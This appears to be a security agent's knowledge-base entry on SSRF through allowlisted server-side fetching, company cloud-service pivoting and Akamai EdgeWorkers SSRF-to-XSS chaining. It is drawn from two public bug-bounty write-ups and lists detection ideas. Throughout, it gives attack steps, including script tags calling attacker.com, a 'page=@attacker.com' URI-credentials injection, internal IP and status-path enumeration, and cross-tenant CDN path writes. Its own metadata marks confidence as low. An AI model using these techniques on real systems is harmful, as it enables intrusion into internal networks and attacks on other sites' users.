---
agent: webapp
version: 3
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 2
claims: 106
single_source_claims: 54
uncited_claims: 52
confidence: low
from_proposal: 20261213-075145.json
---

# SSRF via Server-Side Resource Fetching and Cloud Service Pivoting

Server-side fetching of remote resources (JavaScript, stylesheets, images) often restricts allowed domains to trusted sources like the company's own domains. By hosting content on the company's own cloud services (App Engine, S3, Azure), attackers can satisfy domain allowlists while using cloud service logs to discover internal network IPs that originate server-side requests. These internal IPs can then be used directly to access unauthenticated internal services. Additionally, SSRF vulnerabilities in edge compute environments (Akamai EdgeWorkers) can be chained with CSP bypasses and framework-specific behavior for escalation to XSS.

## When this applies

- Features that fetch and parse remote resources server-side (JavaScript sanitizers, CSS preprocessors, image processors)
- Applications with domain allowlists restricting fetched resources to company-owned domains
- Environments where company operates public cloud services (App Engine, AWS, Azure) on same infrastructure as production
- Internal monitoring, status, and health-check endpoints without authentication
- Server-side rendering or preprocessing of user-provided URLs
- Edge compute environments (Akamai EdgeWorkers, Cloudflare Workers, AWS Lambda@Edge) [8527323b3e8551f3-webapp]
- Failover and fallback page rendering systems with URL construction [8527323b3e8551f3-webapp]

## Triage signals

- Server-side fetching feature with domain restrictions (only google.com, gstatic.com, etc.)
- Error messages indicating "external resource not accessible" or similar domain validation
- Company operates public cloud platforms (App Engine, Lambda, Azure Functions)
- Long response times (30+ seconds) suggesting network-level timeouts rather than immediate rejection
- Unusually large response sizes (1 MB when expecting errors) indicating successful internal content retrieval
- Private IP ranges (10.x.x.x, 172.16-31.x.x, 192.168.x.x) visible in any application logs
- Edge compute debug headers or trace functionality (Pragma: akamai-x-ew-debug-subrequest) [8527323b3e8551f3-webapp]
- JavaScript stack traces revealing URL construction logic [8527323b3e8551f3-webapp]
- Failover page parameters or URL-building patterns in edge compute responses [8527323b3e8551f3-webapp]

## Investigation path

### Test server-side fetching behavior

1. Identify features accepting remote resource URLs (script src, link href, img src in user content) [5f46d2a63a27cf36]
2. Test with attacker-controlled domain:
   ```html
   <script src="https://attacker.com/test.js"></script>
   ```
3. Observe error message revealing domain restrictions [5f46d2a63a27cf36]
4. Note which domains are explicitly allowed (company TLDs, CDN domains)

### Leverage company cloud services as stepping stone

1. Create resource on company's cloud platform (App Engine, S3 bucket with public read, Azure Blob) [5f46d2a63a27cf36]
2. Host benign test file and reference it in vulnerable feature:
   ```html
   <script src="https://[project-id].appspot.com/test.js"></script>
   ```
3. Verify server successfully fetches the resource (check for parsing errors, rendered output, or different error messages)
4. Monitor cloud service logs for request source IP [5f46d2a63a27cf36]
5. If source IP is private range (10.x.x.x), note the exact IP and adjacent IPs (10.x.x.1, 10.x.x.255)

### Test direct internal IP access

1. Use discovered internal IP directly in resource URL [5f46d2a63a27cf36]:
   ```html
   <script src="http://10.x.x.201/"></script>
   ```
2. Wait for full timeout period (30+ seconds for network-level blocks) [5f46d2a63a27cf36]
3. If response is unusually large (>100 KB when expecting errors), capture and analyze content
4. Look for monitoring pages, status endpoints, or service dashboards in response

### Enumerate adjacent IPs and common paths

1. Test adjacent IPs in same subnet [5f46d2a63a27cf36]:
   ```
   http://10.x.x.1/
   http://10.x.x.254/
   ```
2. Test common monitoring and status paths on each IP [5f46d2a63a27cf36]:
   ```
   http://10.x.x.1/status
   http://10.x.x.1/getstatus
   http://10.x.x.1/health
   http://10.x.x.1/metrics
   http://10.x.x.1/debug
   ```
3. Document all accessible endpoints and response content
4. Prioritize endpoints returning structured data (JSON, XML, HTML tables) with infrastructure details

### Extract sensitive information from responses

1. Parse monitoring pages for [5f46d2a63a27cf36]:
   - Internal service names and versions
   - Job and task details
   - Hardware specifications
   - Permission and access control settings
   - Internal URLs and endpoints
   - Configuration parameters
2. Identify additional internal services mentioned in responses
3. Test newly discovered internal URLs via the same SSRF vector

### Test edge compute SSRF with URI credentials

1. Identify edge compute debug functionality (Akamai EdgeWorkers, Cloudflare Workers trace) *(via debug headers like Pragma: akamai-x-ew-debug-subrequest)* [8527323b3e8551f3-webapp]
2. Enable debug mode to observe JavaScript stack traces *(via authenticated debug tokens or leaked debug keys)* [8527323b3e8551f3-webapp]
3. Analyze stack traces for URL construction patterns *(via response body)* → Look for string concatenation like `https://redacted.com${page}` [8527323b3e8551f3-webapp]
4. Test URI credentials syntax to inject alternative host *(via page=@attacker.com or similar parameter)* → Example: `https://redacted.com@attacker.com` becomes request to attacker.com [8527323b3e8551f3-webapp]
5. If SSRF is limited to CDN/edge network, pivot to HTML injection via controlling rendered content [8527323b3e8551f3-webapp]
6. Test for CSP bypass via framework-specific rewriting behavior (nonce injection, base tag manipulation) [8527323b3e8551f3-webapp]

## Common vulnerable patterns

- **Domain allowlist bypass**: Only checking domain suffix without origin validation [5f46d2a63a27cf36]
- **Cloud service trust**: Treating company's public cloud services as trusted without considering attacker usage
- **Unauthenticated monitoring**: Status and health endpoints without IP restrictions or authentication [5f46d2a63a27cf36]
- **Verbose debugging**: Production monitoring pages with excessive internal infrastructure details [5f46d2a63a27cf36]
- **Long timeouts**: Network-level timeouts (30+ seconds) that allow full data retrieval before connection close
- **URL construction SSRF**: Edge compute failover logic building URLs via string concatenation with user-controlled parameters [8527323b3e8551f3-webapp]
- **URI credentials exploitation**: Using `${param}` in URL construction vulnerable to `@attacker.com` injection [8527323b3e8551f3-webapp]
- **Debug key leakage**: Edge compute debug functionality exposed via leaked HMAC keys in HTTP headers [8527323b3e8551f3-webapp]

## Proof of impact

- **Internal network access**: Show retrieval of content from private IP ranges
- **Infrastructure disclosure**: Document sensitive details leaked in monitoring pages (service names, IPs, configurations)
- **Lateral movement potential**: Demonstrate discovery of additional internal services via extracted URLs
- **Unauthenticated access**: Prove internal endpoints lack authentication by showing detailed responses
- **Maximum potential impact**: Frame findings around worst-case scenarios even if not fully exploited [5f46d2a63a27cf36]
- **SSRF to XSS escalation**: Chain edge compute SSRF with HTML injection and CSP bypass for full XSS [8527323b3e8551f3-webapp]
- **Platform-wide impact**: Document shared infrastructure allowing exploit to affect multiple tenants/customers [8527323b3e8551f3-webapp]

## Detection ideas

- Monitor server-side fetching for requests to private IP ranges (10.x.x.x, 172.16-31.x.x, 192.168.x.x)
- Alert on unusually large responses (>100 KB) from resource fetching endpoints
- Log and baseline all domains accessed by server-side fetchers; flag new company cloud service usage
- Detect sequential access patterns to adjacent IPs in same subnet within short timeframes
- Flag requests to internal monitoring paths (/status, /health, /metrics, /getstatus) from public-facing services
- Monitor cloud service (App Engine, Lambda) logs for requests originating from production infrastructure IPs
- Alert on edge compute debug header usage (Pragma: akamai-x-ew-debug-subrequest) from non-administrative sources [8527323b3e8551f3-webapp]
- Detect URI credentials syntax patterns in URL parameters (`@` symbol in URL construction contexts) [8527323b3e8551f3-webapp]
- Monitor for requests to NetStorage or shared CDN storage paths with domain names in predictable path formats [8527323b3e8551f3-webapp]

## Pitfalls

- Long timeouts may appear to fail but still deliver full response—wait for complete timeout before concluding request failed [5f46d2a63a27cf36]
- Initial domain allowlist bypass may require multiple attempts with different cloud service subdomains
- Internal IPs may not appear in all cloud service logs—test with different request types (GET, POST, WebSocket)
- Some monitoring endpoints require specific User-Agent or headers—try common patterns (curl, wget, browser strings)
- Response size alone doesn't guarantee success—parse content to verify it's internal rather than error page
- Programs may debate severity of info-leak SSRF—emphasize maximum potential impact and unauthenticated internal access [5f46d2a63a27cf36]
- Edge compute SSRF may be limited to CDN network; pivot to content control and CSP bypass rather than external exfiltration [8527323b3e8551f3-webapp]
- Debug functionality may require leaked credentials/keys; check for debug variable disclosure in HTTP headers first [8527323b3e8551f3-webapp]

## Related techniques

- Classic SSRF via URL parameters
- DNS rebinding for TOCTOU bypass
- SSRF via file upload (XXE, PDF, Office documents)
- Cloud metadata service access (169.254.169.254)
- WebSocket SSRF
- CSP bypass techniques
- HTML injection and base tag manipulation

## Real-world cases

- Google Sites/Caja SSRF: Server-side JavaScript fetching only allowed Google-owned domains; researcher hosted file on App Engine, discovered source IP 10.x.x.201 in logs, accessed internal Borglet monitoring pages at 10.x.x.201 and 10.x.x.1 with detailed infrastructure information; $13,337 bounty based on maximum potential impact despite being info-leak [5f46d2a63a27cf36]
- Akamai EdgeWorkers SSRF to XSS: Leaked EdgeWorkers debug key enabled stack trace visibility revealing URL construction `https://redacted.com${page}`; exploited with URI credentials syntax `page=@psres.net` for SSRF within Akamai network; chained with base tag quote-breaking and nonce injection to bypass CSP, achieving platform-wide XSS affecting OpenAI, Spotify, Reddit websites; also used predictable NetStorage paths to control other websites' failover content [8527323b3e8551f3-webapp]

## Open questions

- What specific monitoring paths beyond /status and /getstatus are commonly exposed on internal infrastructure? [5f46d2a63a27cf36]
- How can SSRF be chained with discovered internal service arguments or URLs for privilege escalation? [5f46d2a63a27cf36]
- Are there cloud services beyond App Engine (Lambda, Cloud Functions, Cloud Run) that log source IPs in similar ways?
- What authentication mechanisms should be present on internal monitoring endpoints to prevent this class of SSRF exploitation? [5f46d2a63a27cf36]
- What other edge compute platforms beyond Akamai EdgeWorkers have similar debug functionality and nonce injection behavior? [8527323b3e8551f3-webapp]
- How common is predictable shared storage path format across CDN providers that enables cross-tenant content control? [8527323b3e8551f3-webapp]

## Takeaways

- When a server-side fetching feature only allows specific domains (like company-owned domains), test if you can use the company's own cloud services (App Engine, EC2, Azure, etc.) as a stepping stone—check logs for internal source IPs [5f46d2a63a27cf36]
- If you identify an internal source IP in logs from a cloud service, immediately test using that IP or adjacent IPs directly in the SSRF-vulnerable parameter, even if initial timeout suggests blocking [5f46d2a63a27cf36]
- On features that sanitize or parse remote resources server-side (like Caja parsing remote JavaScript), always test for SSRF even if the primary vulnerability isn't exploitable [5f46d2a63a27cf36]
- When response size is unexpectedly large (1 MB vs typical 1 KB error), that's a strong signal you've successfully accessed internal content—don't close the page on timeout [5f46d2a63a27cf36]
- Status and monitoring endpoints (like /getstatus, /status, /health) on internal infrastructure often lack authentication and leak valuable information about services, jobs, and other internal endpoints [5f46d2a63a27cf36]
- After confirming SSRF with one IP, test adjacent IPs in the same subnet (10.x.x.1 when you have 10.x.x.201) and common monitoring paths on each [5f46d2a63a27cf36]
- Document the exact bounty amount and program's reasoning for severity—Google paying $13,337 for info-leak SSRF based on 'maximum potential impact' shows how they evaluate unauthenticated internal access [5f46d2a63a27cf36]
- When you find edge compute debug functionality (Akamai EdgeWorkers trace, Cloudflare Workers debug), immediately check for debug key disclosure in HTTP headers and test if debug tokens can be forged with leaked HMAC keys [8527323b3e8551f3-webapp]
- On edge compute SSRF limited to CDN network, analyze JavaScript stack traces for URL construction patterns and test URI credentials syntax (`page=@attacker.com`) to redirect requests [8527323b3e8551f3-webapp]
- For SSRF that only reaches internal infrastructure, pivot to HTML injection via controlling rendered content, then look for CSP bypass in framework-specific rewriting logic (nonce injection, base tag quote-breaking) [8527323b3e8551f3-webapp]
- On shared CDN storage (NetStorage, S3 for failover pages), test if path format is predictable and allows writing to paths that other tenants/websites will render [8527323b3e8551f3-webapp]

## Sources

- [5f46d2a63a27cf36](https://opnsec.com/2018/07/into-the-borg-ssrf-inside-google-production-network/)
- [8527323b3e8551f3-webapp](https://portswigger.net/research/pwned-as-intended)